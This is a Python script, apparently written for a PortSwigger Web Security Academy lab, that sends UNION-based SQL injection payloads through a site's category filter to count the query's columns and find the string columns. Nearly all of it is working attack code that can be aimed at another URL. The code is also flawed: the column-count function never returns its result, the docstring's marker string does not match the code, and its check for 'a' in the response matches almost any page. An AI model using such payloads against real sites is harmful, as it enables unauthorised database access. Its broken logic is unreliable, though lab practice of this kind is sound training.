"""
This script is used to determine which columns in the SQL query are string columns. It does this by injecting a payload that selects a string value ('DgFMoQ') in each column, one at a time. If the string value appears in the response, then that column is a string column.
The script can be modified to test for different string values or to test for other types of columns (e.g., numeric columns) by changing the payload accordingly.
"""
import requests

def get_columns_union(field):
    cols=1
    while True:
        payload = f"' UNION SELECT null{', null'*(cols-1)} -- "
        response = session.get(url + field + payload)
        if 'Internal Server Error' not in response.text:
            print(f"Number of columns: {cols}")
            break
        cols += 1

def check_columns(n, field):
    for i in range(1, n+1):
        payload = "' UNION SELECT " + ", ".join(["null"]*(i-1) + ["'a'"] + ["null"]*(n-i)) + " -- "
        response = session.get(url + field + payload)
        if 'a' in response.text:
            print(f"Column {i} is a string column.")
        else:
            print(f"Column {i} is not a string column.")

session = requests.session()
url = 'https://0aa7009604ff50f881ccacae0036004f.web-security-academy.net/'
field = 'filter?category='
cols = get_columns_union(field)
check_columns(cols, field)

